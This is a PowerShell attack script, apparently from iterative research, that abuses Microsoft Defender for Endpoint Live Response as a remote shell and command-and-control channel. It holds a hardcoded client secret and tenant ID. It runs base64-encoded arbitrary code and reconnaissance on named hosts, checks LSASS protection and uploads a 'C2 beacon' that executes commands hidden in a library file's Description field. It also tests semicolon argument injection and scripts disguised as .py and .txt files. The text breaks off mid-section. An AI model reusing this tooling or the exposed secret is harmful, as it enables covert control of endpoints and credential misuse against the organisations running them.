########################################################################
# ITER10-ITER4: EXEC METHODS FOCUS — Interactive Shell via Live Response
# Priority: "exec methods are the most interesting for interactive shell
#            functionality via lr" (user directive)
#
# FOCUS AREAS:
#   S1: Interactive Shell Simulation — submit cmd, get output, submit next
#   S2: Fix Autonomous C2 (hasParameters fix + proper session wait)
#   S3: Multi-Command Stacking — batch execution patterns
#   S4: Cross-OS Exec Validation (ws3 Win10, fs1 Server2022)
#   S5: Exec Method Catalog — enumerate ALL working exec paths
#   S6: Session Management Probing — timing, concurrency, limits
#
# KEY FIX: All RunScript calls use Wait-LRComplete to avoid 400 from
# ActiveRequestAlreadyExists. Each exec waits for previous to finish.
########################################################################

$ErrorActionPreference = 'Continue'
[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12

# --- AUTH ---
$tenant = 'a92a42cd-bf8c-46ba-aa4e-64cbc9e030d9'
$appId = '38c8e1eb-13be-4d80-9310-728d782c1e37'
$secret = 'wxi8Q~S6YWoJnvoEmeIKr4pyIcCHaQJTo3CdDcCD'
$ws4 = '0eb5275e814daed7bd60d139a48e9fed6bc61d56'
$ws3 = 'fb01df395eef8fd24a0c85ecfea2ad485a3a295d'
$fs1 = '9f0a2563915460ec5ac4fe6e6fc3a7ae0e81cc8a'
$ws2 = 'b0b5282ec14e5f05707d6c3154050610777bcbde'

$escapedSecret = [uri]::EscapeDataString($secret)
$tokenBody = "grant_type=client_credentials&client_id=$appId&client_secret=$escapedSecret&resource=https://api.securitycenter.microsoft.com"
$tokenResp = Invoke-RestMethod -Method POST -Uri "https://login.microsoftonline.com/$tenant/oauth2/token" -Body $tokenBody -ContentType 'application/x-www-form-urlencoded'
$token = $tokenResp.access_token
$headers = @{ 'Authorization' = "Bearer $token"; 'Content-Type' = 'application/json' }
Write-Output "AUTH: OK token=$($token.Substring(0,20))..."

$results = @{}
$SEP = ' | '

function Log-Result($name, $output, $status) {
    $results[$name] = @{
        Output = $output
        Status = $status
        Timestamp = (Get-Date -Format 'yyyy-MM-dd HH:mm:ss')
    }
    Write-Output "[$name] $status"
}

# CRITICAL FIX: Wait for LR action to complete before starting next
function Wait-LRComplete($machineId, $actionId, $maxWaitSec) {
    if (-not $maxWaitSec) { $maxWaitSec = 300 }
    $elapsed = 0
    $interval = 10
    while ($elapsed -lt $maxWaitSec) {
        try {
            $status = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineactions/$actionId" -Headers $headers -Method GET
            $state = $status.status
            if ($state -eq 'Succeeded' -or $state -eq 'Failed' -or $state -eq 'Cancelled' -or $state -eq 'TimeOut') {
                return $status
            }
        } catch {
            # Ignore polling errors
        }
        Start-Sleep -Seconds $interval
        $elapsed += $interval
    }
    return $null
}

# Get script output from completed action
function Get-LROutput($actionId, $commandIndex) {
    if (-not $commandIndex) { $commandIndex = 0 }
    try {
        $dlResp = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineactions/$actionId/GetLiveResponseResultDownloadLink(index=$commandIndex)" -Headers $headers -Method GET
        $dlUrl = $dlResp.value
        if ($dlUrl) {
            $rawResp = Invoke-RestMethod -Uri $dlUrl -Method GET
            if ($rawResp.value) {
                return $rawResp.value
            }
            return ($rawResp | Out-String).Trim()
        }
    } catch {
        return "DL_ERROR: $($_.Exception.Message)"
    }
    return "NO_OUTPUT"
}

# Execute and WAIT for completion, return full output
function Execute-LR-Wait($machineId, $scriptName, $args_val, $comment, $timeoutSec) {
    if (-not $timeoutSec) { $timeoutSec = 300 }
    if (-not $comment) { $comment = 'iter10_iter4' }
    $body = @{
        Commands = @(@{
            type = 'RunScript'
            params = @(@{ key = 'ScriptName'; value = $scriptName })
        })
        Comment = $comment
    }
    if ($args_val) {
        $body.Commands[0].params += @{ key = 'Args'; value = $args_val }
    }
    $bodyJson = $body | ConvertTo-Json -Depth 10

    # Submit with retry for active session conflicts
    $maxRetries = 5
    $attempt = 0
    $resp = $null
    while ($attempt -lt $maxRetries) {
        $attempt++
        try {
            $resp = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machines/$machineId/runliveresponse" -Headers $headers -Method POST -Body $bodyJson
            break
        } catch {
            $errMsg = $_.Exception.Message
            if ($errMsg -match 'ActiveRequestAlreadyExists' -or $errMsg -match '429') {
                Write-Output "  RETRY $attempt/5: waiting 30s for active session to clear..."
                Start-Sleep -Seconds 30
            } else {
                return @{ Error = $errMsg; ActionId = $null; Output = $null }
            }
        }
    }
    if (-not $resp) {
        return @{ Error = "MAX_RETRIES_EXCEEDED"; ActionId = $null; Output = $null }
    }

    $actionId = $resp.id
    Write-Output "  ActionId=$actionId -- waiting for completion..."

    # Wait for completion
    $finalStatus = Wait-LRComplete $machineId $actionId $timeoutSec
    if (-not $finalStatus) {
        return @{ Error = "TIMEOUT"; ActionId = $actionId; Output = $null }
    }

    $state = $finalStatus.status
    if ($state -ne 'Succeeded') {
        $errInfo = ""
        if ($finalStatus.commands) {
            foreach ($cmd in $finalStatus.commands) {
                if ($cmd.errors) { $errInfo += ($cmd.errors | Out-String) }
                if ($cmd.commandStatus) { $errInfo += " cmdStatus=$($cmd.commandStatus)" }
            }
        }
        return @{ Error = "STATUS=$state $errInfo"; ActionId = $actionId; Output = $null }
    }

    # Get actual output
    $output = Get-LROutput $actionId 0
    return @{ Error = $null; ActionId = $actionId; Output = $output }
}

# B64 encode for executor (MUST use Unicode/UTF-16LE)
function Encode-B64($code) {
    $bytes = [System.Text.Encoding]::Unicode.GetBytes($code)
    return [Convert]::ToBase64String($bytes)
}

function Upload-ScriptCurl($fileName, $content, $desc, $hasParams) {
    $tmpFile = [System.IO.Path]::GetTempFileName()
    [System.IO.File]::WriteAllText($tmpFile, $content)
    $descParam = if ($desc) { $desc } else { '' }
    $hpParam = if ($hasParams) { 'true' } else { 'false' }
    try {
        $curlArgs = @(
            '-s', '-o', '-', '-w', '%{http_code}',
            '-X', 'POST',
            '-H', "Authorization: Bearer $token",
            '-F', ("file=@" + $tmpFile + ";filename=" + $fileName),
            '-F', "Description=$descParam",
            '-F', "HasParameters=$hpParam",
            '-F', "OverrideIfExists=true",
            'https://api.securitycenter.microsoft.com/api/libraryfiles'
        )
        $resp = & curl.exe @curlArgs 2>&1
        return ($resp | Out-String).Trim()
    } finally {
        Remove-Item $tmpFile -ErrorAction SilentlyContinue
    }
}

########################################################################
# SECTION 1: INTERACTIVE SHELL SIMULATION
# Goal: Prove we can run sequential commands like an interactive shell
# Pattern: submit cmd → wait → get output → submit next cmd → repeat
########################################################################
Write-Output ""
Write-Output "=== SECTION 1: INTERACTIVE SHELL SIMULATION ==="

# Command 1: System enumeration
$cmd1 = @'
$out = @()
$out += "=== SHELL_CMD_1: SYSTEM INFO ==="
$out += "Hostname: $env:COMPUTERNAME"
$out += "User: $(whoami)"
$out += "OS: $([System.Environment]::OSVersion.VersionString)"
$out += "PS: $($PSVersionTable.PSVersion)"
$out += "PID: $PID"
$out += "Uptime: $((Get-CimInstance Win32_OperatingSystem).LastBootUpTime)"
$out += "Domain: $env:USERDNSDOMAIN"
$out += "SHELL_CMD_1_DONE"
$out -join "`n"
'@

$b64_1 = Encode-B64 $cmd1
$r1 = Execute-LR-Wait $ws4 'st3_b64exec.ps1' $b64_1 'iter4_shell_cmd1'
if ($r1.Error) {
    Log-Result "S1_T1_SHELL_CMD1" "ERROR: $($r1.Error)" "FAILED"
} else {
    Log-Result "S1_T1_SHELL_CMD1" $r1.Output "SUCCESS"
}

Start-Sleep -Seconds 5

# Command 2: Process listing (uses output from cmd1 context awareness)
$cmd2 = @'
$out = @()
$out += "=== SHELL_CMD_2: PROCESS SURVEY ==="
$procs = Get-Process | Sort-Object WorkingSet64 -Descending | Select-Object -First 10
foreach ($p in $procs) {
    $ws = [math]::Round($p.WorkingSet64/1MB, 1)
    $out += "  PID=$($p.Id) Name=$($p.ProcessName) WS=${ws}MB"
}
$out += "Total processes: $((Get-Process).Count)"
$out += "SHELL_CMD_2_DONE"
$out -join "`n"
'@

$b64_2 = Encode-B64 $cmd2
$r2 = Execute-LR-Wait $ws4 'st3_b64exec.ps1' $b64_2 'iter4_shell_cmd2'
if ($r2.Error) {
    Log-Result "S1_T2_SHELL_CMD2" "ERROR: $($r2.Error)" "FAILED"
} else {
    Log-Result "S1_T2_SHELL_CMD2" $r2.Output "SUCCESS"
}

Start-Sleep -Seconds 5

# Command 3: Network survey
$cmd3 = @'
$out = @()
$out += "=== SHELL_CMD_3: NETWORK SURVEY ==="
$adapters = Get-NetAdapter | Where-Object Status -eq Up
foreach ($a in $adapters) {
    $ips = (Get-NetIPAddress -InterfaceIndex $a.InterfaceIndex -ErrorAction SilentlyContinue | Where-Object AddressFamily -eq 'IPv4').IPAddress -join ','
    $out += "  Adapter=$($a.Name) MAC=$($a.MacAddress) IPs=$ips Speed=$($a.LinkSpeed)"
}
$listeners = Get-NetTCPConnection -State Listen -ErrorAction SilentlyContinue | Select-Object LocalPort -Unique | Sort-Object LocalPort
$out += "Listening ports: $(($listeners.LocalPort -join ','))"
$dns = (Get-DnsClientServerAddress -AddressFamily IPv4 -ErrorAction SilentlyContinue | Select-Object -First 1).ServerAddresses -join ','
$out += "DNS: $dns"
$out += "SHELL_CMD_3_DONE"
$out -join "`n"
'@

$b64_3 = Encode-B64 $cmd3
$r3 = Execute-LR-Wait $ws4 'st3_b64exec.ps1' $b64_3 'iter4_shell_cmd3'
if ($r3.Error) {
    Log-Result "S1_T3_SHELL_CMD3" "ERROR: $($r3.Error)" "FAILED"
} else {
    Log-Result "S1_T3_SHELL_CMD3" $r3.Output "SUCCESS"
}

Start-Sleep -Seconds 5

# Command 4: File system survey
$cmd4 = @'
$out = @()
$out += "=== SHELL_CMD_4: FILE SYSTEM SURVEY ==="
$drives = Get-PSDrive -PSProvider FileSystem
foreach ($d in $drives) {
    $free = [math]::Round($d.Free/1GB, 1)
    $used = [math]::Round($d.Used/1GB, 1)
    $out += "  Drive=$($d.Root) Free=${free}GB Used=${used}GB"
}
$users = Get-ChildItem C:\Users -Directory -ErrorAction SilentlyContinue | Select-Object Name
$out += "User profiles: $(($users.Name -join ', '))"
$shares = Get-SmbShare -ErrorAction SilentlyContinue | Select-Object Name, Path
foreach ($s in $shares) { $out += "  Share=$($s.Name) Path=$($s.Path)" }
$out += "SHELL_CMD_4_DONE"
$out -join "`n"
'@

$b64_4 = Encode-B64 $cmd4
$r4 = Execute-LR-Wait $ws4 'st3_b64exec.ps1' $b64_4 'iter4_shell_cmd4'
if ($r4.Error) {
    Log-Result "S1_T4_SHELL_CMD4" "ERROR: $($r4.Error)" "FAILED"
} else {
    Log-Result "S1_T4_SHELL_CMD4" $r4.Output "SUCCESS"
}

Start-Sleep -Seconds 5

# Command 5: Security posture check
$cmd5 = @'
$out = @()
$out += "=== SHELL_CMD_5: SECURITY POSTURE ==="
$fw = Get-NetFirewallProfile | Select-Object Name, Enabled
foreach ($f in $fw) { $out += "  FW=$($f.Name) Enabled=$($f.Enabled)" }
$av = Get-MpComputerStatus -ErrorAction SilentlyContinue
if ($av) {
    $out += "Defender RT=$($av.RealTimeProtectionEnabled) BehaviorMon=$($av.BehaviorMonitorEnabled)"
    $out += "Defender EngineVer=$($av.AMEngineVersion) SigVer=$($av.AntivirusSignatureVersion)"
    $out += "Defender LastScan=$($av.LastQuickScanEndTime)"
}
$hotfixes = (Get-HotFix -ErrorAction SilentlyContinue | Sort-Object InstalledOn -Descending | Select-Object -First 3)
foreach ($h in $hotfixes) { $out += "  Hotfix=$($h.HotFixID) Installed=$($h.InstalledOn)" }
$out += "SHELL_CMD_5_DONE"
$out -join "`n"
'@

$b64_5 = Encode-B64 $cmd5
$r5 = Execute-LR-Wait $ws4 'st3_b64exec.ps1' $b64_5 'iter4_shell_cmd5'
if ($r5.Error) {
    Log-Result "S1_T5_SHELL_CMD5" "ERROR: $($r5.Error)" "FAILED"
} else {
    Log-Result "S1_T5_SHELL_CMD5" $r5.Output "SUCCESS"
}

########################################################################
# SECTION 2: FIX AUTONOMOUS C2 — Description as Command Channel
# iter3 failed because hasParameters=false. Fix: upload with hasParams=true
# and pass the instruction to read its own description via Args
########################################################################
Write-Output ""
Write-Output "=== SECTION 2: FIX AUTONOMOUS C2 ==="

Start-Sleep -Seconds 10

# Upload a C2 beacon script that reads its own Description via library API
# The script itself authenticates to the API and reads its Description field
$c2ScriptContent = @'
param([Parameter(Position=0)][string]$Token)
# Self-reading C2 beacon: reads own Description from library API
$headers = @{ 'Authorization' = "Bearer $Token"; 'Content-Type' = 'application/json' }
$libs = Invoke-RestMethod -Uri 'https://api.securitycenter.microsoft.com/api/libraryfiles' -Headers $headers -Method GET
$self = $libs.value | Where-Object { $_.fileName -eq 'iter4_c2_beacon.ps1' }
if ($self -and $self.description) {
    $descB64 = $self.description
    try {
        $decoded = [System.Text.Encoding]::Unicode.GetString([Convert]::FromBase64String($descB64))
        Write-Output "C2_CMD_DECODED: $decoded"
        $sb = [ScriptBlock]::Create($decoded)
        $result = & $sb
        Write-Output "C2_RESULT: $result"
    } catch {
        Write-Output "C2_DECODE_ERROR: $_"
        Write-Output "C2_RAW_DESC: $descB64"
    }
} else {
    Write-Output "C2_NO_SELF: fileName not found or no description"
    Write-Output "C2_LIB_COUNT: $($libs.value.Count)"
}
'@

# The B64-encoded command to embed in Description
$c2Command = 'Write-Output "C2_EXEC_OK hostname=$env:COMPUTERNAME user=$(whoami) pid=$PID os=$([System.Environment]::OSVersion.VersionString)"'
$c2CmdB64 = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($c2Command))

# Upload the C2 beacon with the B64 command in Description
$uploadResp = Upload-ScriptCurl 'iter4_c2_beacon.ps1' $c2ScriptContent $c2CmdB64 $true
$httpCode = if ($uploadResp -match '(\d{3})$') { $Matches[1] } else { 'UNKNOWN' }
Log-Result "S2_T1_C2_UPLOAD" "HTTP=$httpCode B64CmdLen=$($c2CmdB64.Length)" $(if ($httpCode -eq '200') { 'UPLOADED' } else { 'FAILED' })

Start-Sleep -Seconds 8

# Execute the C2 beacon — pass the auth token via Args so it can query the API
$r_c2 = Execute-LR-Wait $ws4 'iter4_c2_beacon.ps1' $token 'iter4_c2_exec'
if ($r_c2.Error) {
    Log-Result "S2_T2_C2_EXEC" "ERROR: $($r_c2.Error)" "FAILED"
} else {
    Log-Result "S2_T2_C2_EXEC" $r_c2.Output "SUCCESS"
}

Start-Sleep -Seconds 10

# Update Description with a new command — proving dynamic C2
$newC2Cmd = 'Get-Process | Where-Object { $_.ProcessName -match "sense|defend|msse" } | ForEach-Object { "$($_.Id) $($_.ProcessName) $([math]::Round($_.WorkingSet64/1MB,1))MB" }'
$newC2B64 = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($newC2Cmd))

# Update via library API (overwrite with same content but new Description)
$updateResp = Upload-ScriptCurl 'iter4_c2_beacon.ps1' $c2ScriptContent $newC2B64 $true
$httpCode2 = if ($updateResp -match '(\d{3})$') { $Matches[1] } else { 'UNKNOWN' }
Log-Result "S2_T3_C2_UPDATE" "NewB64Len=$($newC2B64.Length) HTTP=$httpCode2" $(if ($httpCode2 -eq '200') { 'UPDATED' } else { 'FAILED' })

Start-Sleep -Seconds 8

# Execute again — should pick up the NEW command from Description
$r_c2b = Execute-LR-Wait $ws4 'iter4_c2_beacon.ps1' $token 'iter4_c2_exec2'
if ($r_c2b.Error) {
    Log-Result "S2_T4_C2_EXEC2" "ERROR: $($r_c2b.Error)" "FAILED"
} else {
    Log-Result "S2_T4_C2_EXEC2" $r_c2b.Output "SUCCESS"
}

########################################################################
# SECTION 3: MULTI-COMMAND STACKING — Batch Execution Patterns
# Test: 2 commands in single API call, both get output
########################################################################
Write-Output ""
Write-Output "=== SECTION 3: MULTI-COMMAND STACKING ==="

Start-Sleep -Seconds 10

# Test 1: Two B64 commands in one API call
$stack_cmd1 = Encode-B64 'Write-Output "STACK_CMD1: hostname=$env:COMPUTERNAME pid=$PID time=$(Get-Date -Format ''HH:mm:ss'')"'
$stack_cmd2 = Encode-B64 'Write-Output "STACK_CMD2: whoami=$(whoami) uptime=$((Get-CimInstance Win32_OperatingSystem).LastBootUpTime) procs=$((Get-Process).Count)"'

$stackBody = @{
    Commands = @(
        @{
            type = 'RunScript'
            params = @(
                @{ key = 'ScriptName'; value = 'st3_b64exec.ps1' },
                @{ key = 'Args'; value = $stack_cmd1 }
            )
        },
        @{
            type = 'RunScript'
            params = @(
                @{ key = 'ScriptName'; value = 'st3_b64exec.ps1' },
                @{ key = 'Args'; value = $stack_cmd2 }
            )
        }
    )
    Comment = 'iter4_stack'
}
$stackJson = $stackBody | ConvertTo-Json -Depth 10

$maxRetries = 5
$attempt = 0
$stackResp = $null
while ($attempt -lt $maxRetries) {
    $attempt++
    try {
        $stackResp = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machines/$ws4/runliveresponse" -Headers $headers -Method POST -Body $stackJson
        break
    } catch {
        $errMsg = $_.Exception.Message
        if ($errMsg -match 'ActiveRequestAlreadyExists' -or $errMsg -match '429') {
            Write-Output "  STACK RETRY $attempt/5: waiting 30s..."
            Start-Sleep -Seconds 30
        } else {
            Log-Result "S3_T1_STACK_SUBMIT" "ERROR: $errMsg" "FAILED"
            $stackResp = $null
            break
        }
    }
}

if ($stackResp) {
    $stackActionId = $stackResp.id
    Write-Output "  Stack ActionId=$stackActionId -- waiting..."
    $stackStatus = Wait-LRComplete $ws4 $stackActionId 300

    if ($stackStatus -and $stackStatus.status -eq 'Succeeded') {
        # Get output from BOTH commands
        $out1 = Get-LROutput $stackActionId 0
        $out2 = Get-LROutput $stackActionId 1
        Log-Result "S3_T1_STACK_CMD1" $out1 "SUCCESS"
        Log-Result "S3_T2_STACK_CMD2" $out2 "SUCCESS"
    } else {
        $errState = if ($stackStatus) { $stackStatus.status } else { 'TIMEOUT' }
        Log-Result "S3_T1_STACK_SUBMIT" "STATUS=$errState" "FAILED"
    }
}

Start-Sleep -Seconds 10

# Test 2: PutFile + RunScript in one call (proven pattern, re-verify with wait)
$putRunBody = @{
    Commands = @(
        @{
            type = 'PutFile'
            params = @(@{ key = 'FileName'; value = 'iter4_canary.ps1' })
        },
        @{
            type = 'RunScript'
            params = @(
                @{ key = 'ScriptName'; value = 'st3_bare.ps1' }
            )
        }
    )
    Comment = 'iter4_putrun'
}
$putRunJson = $putRunBody | ConvertTo-Json -Depth 10

$attempt = 0
$prResp = $null
while ($attempt -lt 5) {
    $attempt++
    try {
        $prResp = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machines/$ws4/runliveresponse" -Headers $headers -Method POST -Body $putRunJson
        break
    } catch {
        $errMsg = $_.Exception.Message
        if ($errMsg -match 'ActiveRequestAlreadyExists' -or $errMsg -match '429') {
            Start-Sleep -Seconds 30
        } else {
            Log-Result "S3_T3_PUTRUN" "ERROR: $errMsg" "FAILED"
            $prResp = $null
            break
        }
    }
}
if ($prResp) {
    $prActionId = $prResp.id
    $prStatus = Wait-LRComplete $ws4 $prActionId 300
    if ($prStatus -and $prStatus.status -eq 'Succeeded') {
        $prOut = Get-LROutput $prActionId 1  # RunScript is index 1
        Log-Result "S3_T3_PUTRUN" "RunScriptOutput=$prOut" "SUCCESS"
    } else {
        $errState = if ($prStatus) { $prStatus.status } else { 'TIMEOUT' }
        Log-Result "S3_T3_PUTRUN" "STATUS=$errState" "FAILED"
    }
}

########################################################################
# SECTION 4: CROSS-OS EXEC VALIDATION
# Fix from iter3: proper session management with wait-for-completion
# Test on ws3 (Win10) and fs1 (Server2022)
########################################################################
Write-Output ""
Write-Output "=== SECTION 4: CROSS-OS EXEC VALIDATION ==="

Start-Sleep -Seconds 10

# Cross-OS probe command — avoid nested here-strings by using string concat
# The C# Add-Type uses string concatenation to avoid @"..."@ inside @'...'@
$crossOsCmd = @'
$out = @()
$out += "=== CROSS-OS EXEC PROBE ==="
$out += "Hostname: $env:COMPUTERNAME"
$out += "User: $(whoami)"
$out += "OS: $([System.Environment]::OSVersion.VersionString)"
$out += "PS: $($PSVersionTable.PSVersion)"
$out += "PID: $PID"
$out += "Language: $($ExecutionContext.SessionState.LanguageMode)"
$av = Get-MpComputerStatus -ErrorAction SilentlyContinue
if ($av) {
    $out += "Defender_RT: $($av.RealTimeProtectionEnabled)"
    $out += "BehaviorMon: $($av.BehaviorMonitorEnabled)"
}
$lsass = Get-Process lsass -ErrorAction SilentlyContinue
if ($lsass) {
    $out += "LSASS_PID: $($lsass.Id)"
    $csCode = 'using System; using System.Runtime.InteropServices; public class PPLChk { [DllImport("ntdll.dll")] public static extern int NtQueryInformationProcess(IntPtr h, int c, ref int p, int l, ref int r); [DllImport("kernel32.dll")] public static extern IntPtr OpenProcess(uint a, bool i, int p); [DllImport("kernel32.dll")] public static extern bool CloseHandle(IntPtr h); }'
    Add-Type -TypeDefinition $csCode -ErrorAction SilentlyContinue
    try {
        $hProc = [PPLChk]::OpenProcess(0x1000, $false, $lsass.Id)
        if ($hProc -ne [IntPtr]::Zero) {
            $ppl = 0; $retLen = 0
            $nt = [PPLChk]::NtQueryInformationProcess($hProc, 61, [ref]$ppl, 4, [ref]$retLen)
            $out += "LSASS_PPL: 0x$($ppl.ToString('X2')) (NTSTATUS=$nt)"
            [void][PPLChk]::CloseHandle($hProc)
        }
    } catch {
        $out += "PPL_ERROR: $_"
    }
}
$conns = Get-NetTCPConnection -State Established -ErrorAction SilentlyContinue | Where-Object { $_.RemoteAddress -notmatch '^(127\.|::1|0\.0\.)' } | Select-Object -First 5
foreach ($c in $conns) {
    $procName = (Get-Process -Id $c.OwningProcess -ErrorAction SilentlyContinue).ProcessName
    $out += "  TCP: $($c.LocalPort)->$($c.RemoteAddress):$($c.RemotePort) ($procName)"
}
$out += "CROSS_OS_DONE"
$out -join "`n"
'@

$crossB64 = Encode-B64 $crossOsCmd

# Test on ws3 (Win10)
$r_ws3 = Execute-LR-Wait $ws3 'st3_b64exec.ps1' $crossB64 'iter4_crossos_ws3'
if ($r_ws3.Error) {
    Log-Result "S4_T1_WS3_EXEC" "ERROR: $($r_ws3.Error)" "FAILED"
} else {
    Log-Result "S4_T1_WS3_EXEC" $r_ws3.Output "SUCCESS"
}

Start-Sleep -Seconds 10

# Test on fs1 (Server 2022)
$r_fs1 = Execute-LR-Wait $fs1 'st3_b64exec.ps1' $crossB64 'iter4_crossos_fs1'
if ($r_fs1.Error) {
    Log-Result "S4_T2_FS1_EXEC" "ERROR: $($r_fs1.Error)" "FAILED"
} else {
    Log-Result "S4_T2_FS1_EXEC" $r_fs1.Output "SUCCESS"
}

########################################################################
# SECTION 5: EXEC METHOD CATALOG — All Working Execution Paths
# Enumerate every confirmed way to execute code via LR API
########################################################################
Write-Output ""
Write-Output "=== SECTION 5: EXEC METHOD CATALOG ==="

Start-Sleep -Seconds 10

# Method 1: Direct script execution (st3_bare.ps1)
$r_m1 = Execute-LR-Wait $ws4 'st3_bare.ps1' $null 'iter4_method_bare'
if ($r_m1.Error) {
    Log-Result "S5_T1_METHOD_BARE" "ERROR: $($r_m1.Error)" "FAILED"
} else {
    Log-Result "S5_T1_METHOD_BARE" $r_m1.Output "SUCCESS"
}

Start-Sleep -Seconds 8

# Method 2: B64 executor (arbitrary code via Args)
$m2_code = Encode-B64 'Write-Output "METHOD_B64: pid=$PID host=$env:COMPUTERNAME exec=OK"'
$r_m2 = Execute-LR-Wait $ws4 'st3_b64exec.ps1' $m2_code 'iter4_method_b64'
if ($r_m2.Error) {
    Log-Result "S5_T2_METHOD_B64" "ERROR: $($r_m2.Error)" "FAILED"
} else {
    Log-Result "S5_T2_METHOD_B64" $r_m2.Output "SUCCESS"
}

Start-Sleep -Seconds 8

# Method 3: CMD wrapper via B64 (cmd.exe /c)
$m3_code = Encode-B64 '$r = cmd.exe /c "whoami /priv 2>&1"; Write-Output "METHOD_CMD: $r"'
$r_m3 = Execute-LR-Wait $ws4 'st3_b64exec.ps1' $m3_code 'iter4_method_cmd'
if ($r_m3.Error) {
    Log-Result "S5_T3_METHOD_CMD" "ERROR: $($r_m3.Error)" "FAILED"
} else {
    Log-Result "S5_T3_METHOD_CMD" $r_m3.Output "SUCCESS"
}

Start-Sleep -Seconds 8

# Method 4: Args forbidden char injection (semicolon chaining)
$r_m4 = Execute-LR-Wait $ws4 'st3_argsforbidden.ps1' 'echo METHOD_ARGS_INJECT ; whoami ; echo CHAIN_OK' 'iter4_method_argschain'
if ($r_m4.Error) {
    Log-Result "S5_T4_METHOD_ARGS" "ERROR: $($r_m4.Error)" "FAILED"
} else {
    Log-Result "S5_T4_METHOD_ARGS" $r_m4.Output "SUCCESS"
}

Start-Sleep -Seconds 8

# Method 5: .py disguised file execution
$r_m5 = Execute-LR-Wait $ws4 'disguised_ps_test.py' $null 'iter4_method_py'
if ($r_m5.Error) {
    Log-Result "S5_T5_METHOD_PY" "ERROR: $($r_m5.Error)" "FAILED"
} else {
    Log-Result "S5_T5_METHOD_PY" $r_m5.Output "SUCCESS"
}

Start-Sleep -Seconds 8

# Method 6: .txt disguised file execution
$r_m6 = Execute-LR-Wait $ws4 'disguised_ps_test.txt' $null 'iter4_method_txt'
if ($r_m6.Error) {
    Log-Result "S5_T6_METHOD_TXT" "ERROR: $($r_m6.Error)" "FAILED"
} else {
    Log-Result "S5_T6_METHOD_TXT" $r_m6.Output "SUCCESS"
}

Start-Sleep -Seconds 8

# Method 7: Self-reading C2 beacon (from S2)
$r_m7 = Execute-LR-Wait $ws4 'iter4_c2_beacon.ps1' $token 'iter4_method_c2'
if ($r_m7.Error) {
    Log-Result "S5_T7_METHOD_C2" "ERROR: $($r_m7.Error)" "FAILED"
} else {
    Log-Result "S5_T7_METHOD_C2" $r_m7.Output "SUCCESS"
}

########################################################################
# SECTION 6: SESSION MANAGEMENT PROBING
# Test: timing between commands, concurrent submissions, action limits
########################################################################
Write-Output ""
Write-Output "=== SECTION 6: SESSION MANAGEMENT PROBING ==="

Start-Sleep -Seconds 10

# Test 1: Rapid sequential execution (how fast can we chain?)
$startTime = Get-Date
$rapid_cmd = Encode-B64 'Write-Output "RAPID_OK time=$(Get-Date -Format ''HH:mm:ss.fff'')"'
$r_rapid = Execute-LR-Wait $ws4 'st3_b64exec.ps1' $rapid_cmd 'iter4_rapid_1'
$elapsed1 = ((Get-Date) - $startTime).TotalSeconds
if ($r_rapid.Error) {
    Log-Result "S6_T1_RAPID_1" "ERROR: $($r_rapid.Error) elapsed=${elapsed1}s" "FAILED"
} else {
    Log-Result "S6_T1_RAPID_1" "$($r_rapid.Output) elapsed=${elapsed1}s" "SUCCESS"
}

# Immediate second command (no sleep)
$startTime2 = Get-Date
$rapid_cmd2 = Encode-B64 'Write-Output "RAPID2_OK time=$(Get-Date -Format ''HH:mm:ss.fff'')"'
$r_rapid2 = Execute-LR-Wait $ws4 'st3_b64exec.ps1' $rapid_cmd2 'iter4_rapid_2'
$elapsed2 = ((Get-Date) - $startTime2).TotalSeconds
if ($r_rapid2.Error) {
    Log-Result "S6_T2_RAPID_2" "ERROR: $($r_rapid2.Error) elapsed=${elapsed2}s" "FAILED"
} else {
    Log-Result "S6_T2_RAPID_2" "$($r_rapid2.Output) elapsed=${elapsed2}s" "SUCCESS"
}

# Test 2: Action history count (how many actions total)
Start-Sleep -Seconds 5
try {
    $actions = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineactions?`$filter=machineId eq '$ws4'&`$top=100&`$orderby=creationDateTimeUtc desc" -Headers $headers -Method GET
    $actionCount = $actions.value.Count
    $lastActions = $actions.value | Select-Object -First 5
    $actionSummary = @()
    foreach ($a in $lastActions) {
        $actionSummary += "  $($a.id.Substring(0,8))... type=$($a.type) status=$($a.status) created=$($a.creationDateTimeUtc)"
    }
    Log-Result "S6_T3_ACTION_HISTORY" "Total=$actionCount`n$($actionSummary -join "`n")" "SUCCESS"
} catch {
    Log-Result "S6_T3_ACTION_HISTORY" "ERROR: $($_.Exception.Message)" "FAILED"
}

# Test 3: Concurrent submission to DIFFERENT machines (should both work)
Start-Sleep -Seconds 5
$concCmd = Encode-B64 'Write-Output "CONCURRENT_OK host=$env:COMPUTERNAME time=$(Get-Date -Format ''HH:mm:ss'')"'

# Submit to ws4 and ws2 "simultaneously" (without waiting)
$body_ws4 = @{
    Commands = @(@{
        type = 'RunScript'
        params = @(
            @{ key = 'ScriptName'; value = 'st3_b64exec.ps1' },
            @{ key = 'Args'; value = $concCmd }
        )
    })
    Comment = 'iter4_concurrent_ws4'
} | ConvertTo-Json -Depth 10

$body_ws2 = @{
    Commands = @(@{
        type = 'RunScript'
        params = @(
            @{ key = 'ScriptName'; value = 'st3_b64exec.ps1' },
            @{ key = 'Args'; value = $concCmd }
        )
    })
    Comment = 'iter4_concurrent_ws2'
} | ConvertTo-Json -Depth 10

$aid_ws4 = $null
$aid_ws2 = $null

try {
    $resp_ws4 = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machines/$ws4/runliveresponse" -Headers $headers -Method POST -Body $body_ws4
    $aid_ws4 = $resp_ws4.id
    Write-Output "  Concurrent ws4 submitted: $aid_ws4"
} catch {
    Log-Result "S6_T4_CONCURRENT_WS4" "SUBMIT_ERROR: $($_.Exception.Message)" "FAILED"
}

try {
    $resp_ws2 = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machines/$ws2/runliveresponse" -Headers $headers -Method POST -Body $body_ws2
    $aid_ws2 = $resp_ws2.id
    Write-Output "  Concurrent ws2 submitted: $aid_ws2"
} catch {
    Log-Result "S6_T5_CONCURRENT_WS2" "SUBMIT_ERROR: $($_.Exception.Message)" "FAILED"
}

# Wait for both
if ($aid_ws4) {
